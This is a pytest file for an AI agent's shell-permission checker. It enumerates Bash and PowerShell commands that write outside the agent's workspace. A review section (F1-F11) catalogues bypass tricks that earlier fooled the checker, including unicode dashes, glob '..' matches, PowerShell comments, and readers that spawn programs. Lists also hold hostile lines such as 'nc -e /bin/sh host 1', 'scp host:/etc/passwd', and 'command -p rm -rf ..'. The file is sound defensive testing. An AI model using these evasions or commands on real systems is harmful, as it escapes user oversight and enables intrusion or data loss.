"""SECURITY (permsec, 2026-12-03): a shell command that writes outside the task's
workspaces is never inside the task, however the target is spelt -- redirects, writer
programs and their destinations, readers that write, a changed directory, escapes and
quotes, wrappers, Bash and PowerShell. The same cases are compared with the native
reader in `crates/mentis-server/tests/native_permissions.rs`."""

import os

import pytest

from mentis.operations import CATEGORIES, DEFAULT_CATEGORIES, describe, read_only

OUTSIDE = [
    ("bash", "echo x > ../plain.txt"),
    ("bash", "echo x > {other}/notes.txt"),
    ("bash", "ls 2> ../err.txt"),
    ("bash", "cargo test > ../log.txt"),
    ("bash", "cat <> ../rw.txt"),
    ("bash", "cp --target-directory={other} README.md"),
    ("bash", "cp -t{other} README.md"),
    ("bash", "env touch {other}/t"),
    ("bash", "env -i touch {other}/t"),
    ("bash", "env cat README.md > ../copy.txt"),
    ("bash", "GIT_DIR={other}/.git git commit -m x"),
    ("bash", "CARGO_TARGET_DIR=../target cargo build"),
    ("bash", "PATH=. ls"),
    ("bash", "env LD_PRELOAD=./x.so cat README.md"),
    ("bash", "awk 'BEGIN{print 1 > \"../awk.txt\"}'"),
    ("bash", "awk '{print | \"sh\"}' README.md"),
    ("bash", "awk -f prog.awk README.md"),
    ("bash", "sort -o ../sorted.txt README.md"),
    ("bash", "uniq README.md ../uniq.txt"),
    ("bash", "sed -n 'w ../sedw.txt' README.md"),
    ("bash", "sed '1e touch ../x' README.md"),
    ("bash", "sed -Ei 's/a/b/' ../x.txt"),
    ("bash", "sed --in-place=.bak 's/a/b/' ../x.txt"),
    ("bash", "find . -fprintf ../found.txt '%p'"),
    ("bash", "git diff --output=../diff.txt"),
    ("bash", "git --work-tree=../other checkout -- ."),
    ("bash", "git worktree add -b feature ../wt"),
    ("bash", "git init ../fresh"),
    ("bash", "cd $HOME && touch x"),
    ("bash", "cd; touch x"),
    ("bash", "cd -; touch x"),
    ("bash", "cd src/a/b; touch ../../x"),
    ("bash", "(cd src) && touch ../x"),
    ("bash", "true || cd src && touch ../x"),
    ("bash", "! cd src/missing && touch ../../x"),
    ("bash", "cd src/deep; for i in 1 2 3; do cd ..; done; touch x"),
    ("bash", "pushd src && popd && popd; touch x"),
    ("bash", "if false; then cd src; fi; touch ../x"),
    ("bash", "echo x > .\\./escape.txt"),
    ("bash", "touch \\.\\./t"),
    ("bash", "echo x > \"..\"/q.txt"),
    ("bash", "echo x > '..'/q.txt"),
    ("bash", "echo x > a*/../../x"),
    ("powershell", "Copy-Item README.md ../c.md"),
    ("powershell", "Copy-Item README.md -Dest ../c.md"),
    ("powershell", "Set-Content -Path:../colon.txt -Value x"),
    ("powershell", "Remove-Item README.md,../x.txt"),
    ("powershell", "Expand-Archive a.zip ../out"),
    ("powershell", "Compress-Archive src ../out.zip"),
    ("powershell", "Set-Location ..; New-Item x"),
    ("powershell", "Set-Content Env:\\PERMSEC x"),
    ("powershell", "New-Item -Path HKCU:\\Software\\Permsec"),
]

#: rev2's review of 261a5c95 (F1-F11, each confirmed in a real shell) and the closed-set
#: audit that followed it: every one was read as inside the task, or as a read.
REVIEW_OUTSIDE = [
    # F1 `--` ends PowerShell's parameters
    ("powershell", "Set-Content -- ../x y"),
    ("powershell", "Set-Content -Value y -- ../x"),
    # F2 PowerShell's other parameter dashes
    ("powershell", "Set-Content –Path ../x y"),
    ("powershell", "Set-Content —Path ../x y"),
    ("powershell", "Set-Content ―Path ../x y"),
    ("powershell", "Out-File –FilePath ../x"),
    ("powershell", "Set-Location –Path ..; ni x"),
    # F3 typographic quotes
    ("powershell", "Set-Content -Path ‘../x’ y"),
    ("powershell", "Set-Content -Path “../x” y"),
    # F4 the FileSystem provider, with its module
    ("powershell", "Set-Content Microsoft.PowerShell.Core\\FileSystem::..\\x y"),
    ("powershell", "Set-Content Core\\FileSystem::..\\x y"),
    ("powershell", "Copy-Item README.md -Destination filesystem::..\\x"),
    # F5 arrays, with and without a space at the comma
    ("powershell", "Set-Content -Path ./README.md, ../x -Value y"),
    ("powershell", "Set-Content README.md, ../x y"),
    ("powershell", "Set-Content README.md,../x y"),
    ("powershell", "Set-Content -Path ./README.md ,../x -Value y"),
    ("powershell", "Set-Content -Path ./README.md , ../x -Value y"),
    # F6 a glob component that matches `..`
    ("bash", "sh -c 'cp README.md .?/target.txt'"),
    ("bash", "sh -c 'echo x > .?/t'"),
    ("bash", "cp README.md .?/target.txt"),
    ("bash", "cp README.md .*/x"),
    ("bash", "cp README.md [.][.]/x"),
    ("bash", "echo x > .?"),
    ("powershell", "Set-Content -Path .?/x y"),
    # F7 a directory change behind `command`, `builtin`, an assignment
    ("bash", "command cd .. && touch x"),
    ("bash", "command cd ..; touch x"),
    ("bash", "command -p cd .. && touch x"),
    ("bash", "builtin cd ..; touch x"),
    ("powershell", "$x = Set-Location ..; New-Item y"),
    # F8 a PowerShell block comment
    ("powershell", "<# x #> Set-Content ../x y"),
    ("powershell", "<#x#>Set-Content ../x y"),
    ("powershell", "Get-ChildItem; <# x #> Set-Content ../x y"),
    # F9 readers that run a program or write
    ("bash", "rg --pre 'touch ../x' foo"),
    ("bash", "rg --pre=sh foo"),
    ("bash", "rg --hostname-bin ./evil foo"),
    ("bash", "fd -x touch ../x"),
    ("bash", "fd -X rm"),
    ("bash", "fd --exec-batch rm"),
    ("bash", "git grep -O'touch ../x' foo"),
    ("bash", "git grep --open-files-in-pager=vi foo"),
    ("bash", "less -o ../x README.md"),
    ("bash", "less -o../x README.md"),
    ("bash", "less --log-file=../x README.md"),
    ("bash", "LESS=-o../x less README.md"),
    ("bash", "LESS='-o../x' git log"),
    ("bash", "tree -R -H . -L 1 .."),
    ("bash", "sort --compress-program=./evil README.md"),
    ("bash", "sort -T .. README.md"),
    ("bash", "date -s 2020-01-01"),
    ("bash", "hostname evil"),
    ("bash", "file -C -m magic"),
    ("bash", "yq -s '.a' x.yaml"),
    ("bash", "ag --pager 'touch ../x' foo"),
    ("bash", "printf -v PATH %s . ; ls"),
    ("bash", "command -p touch ../x"),
    ("bash", "command -p rm -rf .."),
    # F10 git that runs a command
    ("bash", "git rebase --exec 'touch ../x' HEAD~1"),
    ("bash", "git rebase -x 'touch ../x' HEAD~1"),
    ("bash", "git rebase --exec=touch HEAD~1"),
    ("bash", "git bisect run touch ../x"),
    ("bash", "git maintenance start"),
    # F11 pipeline-bound sources, links
    ("powershell", "Get-ChildItem .. | Move-Item -Destination ."),
    ("powershell", "New-Item -ItemType HardLink -Path l -Value ../x"),
    ("powershell", "New-Item -ItemType SymbolicLink -Path l -Value ../x"),
    ("powershell", "ni -Type Junction l -Value .."),
    ("powershell", "mv README.md -Dest:.."),
    # patch writes the files its diff names
    ("bash", "patch -p1 -i fix.diff"),
    # rev2's probes re-run on the fixed readers (permsec 12-04)
    ("bash", "awk '@include \"evil\"' README.md"),
    ("bash", "awk 'BEGIN { s = \"sys\" \"tem\"; @s(\"touch ../x\") }'"),
    ("bash", "tree --output ../x"),
    ("bash", "git -C.. commit -m x"),
    ("bash", "pushd +1 && touch x"),
    ("bash", "git mv README.md ../x"),
    ("bash", "git rm ../x"),
    ("powershell", "$x = Get-Item ../x; $x.IsReadOnly = $false"),
]
OUTSIDE += REVIEW_OUTSIDE

OPTIONAL_OUTSIDE = [
    ("bash", "curl -o ../page.html https://example.com"),
    ("bash", "curl --output=../page.html https://example.com"),
    ("bash", "wget -O ../page.html https://example.com"),
    ("bash", "wget -P {other} https://example.com"),
    ("bash", "git clone https://example.com/r.git {other}/clone"),
    ("bash", "scp host:/etc/passwd ../passwd"),
    ("powershell", "Invoke-WebRequest https://example.com -OutFile ../page.html"),
    # what a consented remote or network program runs, or writes besides its output
    ("bash", "git archive -o ../x.zip HEAD"),
    ("bash", "git fetch --upload-pack='touch ../x' origin"),
    ("bash", "git push --receive-pack='touch ../x' origin"),
    ("bash", "git submodule foreach 'touch ../x'"),
    ("bash", "ssh -o ProxyCommand='touch ../x' host"),
    ("bash", "ssh -F ./cfg host"),
    ("bash", "rsync -e 'touch ../x' a host:b"),
    ("bash", "scp -S ./evil a host:b"),
    ("bash", "curl -w '%output{../x}' https://example.com"),
    ("bash", "wget --config=./rc https://example.com"),
    ("bash", "gh config set editor vim"),
    ("bash", "gh auth setup-git"),
    ("bash", "gh alias set x '!touch ../x' --shell"),
    ("bash", "nc -e /bin/sh host 1"),
    ("bash", "ncat --sh-exec 'touch ../x' host 1"),
]

INSIDE = [
    ("bash", "echo x > notes.txt"),
    ("bash", "echo hello ../world > notes.txt"),
    ("bash", "cd src && touch x.py"),
    ("bash", "cd src; touch x.py"),
    ("bash", "sed -i 's/x/y/' README.md"),
    ("bash", "sed -n '1,5p;/x/d' README.md"),
    ("bash", "awk '$1 > 5 {print $2}' README.md"),
    ("bash", "cargo test > test.log 2>&1"),
    ("bash", "sort -o sorted.txt README.md"),
    ("bash", "env FOO=1 cargo test"),
    ("bash", "RUST_LOG=debug cargo test"),
    ("bash", "git worktree add wt"),
    ("bash", "echo x > \"{ws}/notes.txt\""),
    ("powershell", "Set-Content -Path notes.txt -Value x"),
    ("powershell", "Set-Content -Path {ws}\\notes.txt -Value ../x"),
    ("powershell", "Copy-Item README.md src/c.md"),
    ("bash", "rg foo src"),
    ("bash", "fd -e py"),
    ("bash", "less README.md"),
    ("bash", "git grep foo"),
    ("bash", "git rebase main"),
    ("bash", "git mv README.md src/README.md"),
    ("bash", "touch src/*.py"),
    ("bash", "command -v git"),
    ("bash", "printf '%s' x > notes.txt"),
    ("bash", "sort README.md"),
    ("bash", "tree -L 2 src"),
    ("powershell", "New-Item -ItemType File -Path n.txt -Value '../x'"),
    ("powershell", "Set-Content -Path notes.txt -Value x -Encoding utf8"),
]


@pytest.fixture()
def places(tmp_path):
    ws = tmp_path / "ws"
    (ws / "src" / "deep").mkdir(parents=True)
    (ws / "README.md").write_text("read me\n")
    other = tmp_path / "other"
    other.mkdir()
    return str(ws), str(other)


def _describe(places, shell, command, categories):
    ws, other = places
    command = command.replace("{other}", other.replace("\\", "/")).replace("{ws}", ws)
    request = {"shell_cwd": ws, "shell": shell, "tool_call": {
        "kind": "execute", "title": command, "raw_input": {"command": command},
        "_meta": {"mars/tool": {"name": "PowerShell" if shell == "powershell" else "Bash",
                                "shell": shell}}}}
    return describe(request, cwd=ws, workspaces=[ws], categories=categories,
                    protected=[os.path.join(os.path.dirname(ws), "brain")],
                    run_workspace=ws, shell=shell)


@pytest.mark.parametrize("shell,command", OUTSIDE)
def test_a_write_outside_the_workspace_is_outside(places, shell, command):
    op = _describe(places, shell, command, DEFAULT_CATEGORIES)
    assert not op.within, (op.category, op.resources)
    # a read is granted in every mode: nothing that writes outside may be read as one
    assert not read_only(op), (op.category, op.resources)


@pytest.mark.parametrize("shell,command", OPTIONAL_OUTSIDE)
def test_a_consented_network_command_still_writes_only_inside(places, shell, command):
    op = _describe(places, shell, command, CATEGORIES)
    assert not op.within, (op.category, op.resources)
    # a read is granted in every mode: nothing that writes outside may be read as one
    assert not read_only(op), (op.category, op.resources)


@pytest.mark.parametrize("shell,command", INSIDE)
def test_a_write_inside_the_workspace_stays_routine(places, shell, command):
    op = _describe(places, shell, command, DEFAULT_CATEGORIES)
    assert op.within, (op.category, op.outside)


def test_an_unquoted_windows_path_in_bash_is_checked_where_bash_writes_it(places):
    """Real Bash writes `C:\\a\\b` as one file in its own directory (Git Bash): read as
    the path its author means, with that directory checked too."""
    ws, other = places
    if os.name != "nt":
        pytest.skip("a drive path is a Windows path")
    inside = _describe(places, "bash", f"echo x > {ws}\\notes.txt", DEFAULT_CATEGORIES)
    assert inside.within, inside.outside
    request = {"shell_cwd": other, "shell": "bash", "tool_call": {
        "kind": "execute", "title": f"echo x > {ws}\\notes.txt",
        "raw_input": {"command": f"echo x > {ws}\\notes.txt"},
        "_meta": {"mars/tool": {"name": "Bash", "shell": "bash"}}}}
    away = describe(request, cwd=other, workspaces=[ws], categories=DEFAULT_CATEGORIES,
                    run_workspace=ws, shell="bash")
    assert not away.within


def test_a_shell_named_but_not_known_must_read_alike_as_bash_and_powershell(places):
    """A reported shell other than Bash or PowerShell (`sh`, `cmd`) is not read as Bash: a
    command PowerShell cannot verify (a long-dash parameter) is not inside, as with no shell
    reported -- the native reader's rule."""
    ws, _ = places
    command = "Set-Content –Path ../x y"
    for shell in ("sh", "cmd", "zsh", None):
        request = {"shell_cwd": ws, "tool_call": {
            "kind": "execute", "title": command, "raw_input": {"command": command}}}
        if shell is not None:
            request["shell"] = shell
        op = describe(request, cwd=ws, workspaces=[ws], categories=DEFAULT_CATEGORIES,
                      run_workspace=ws, shell=shell)
        assert not op.within, (shell, op.category, op.resources)
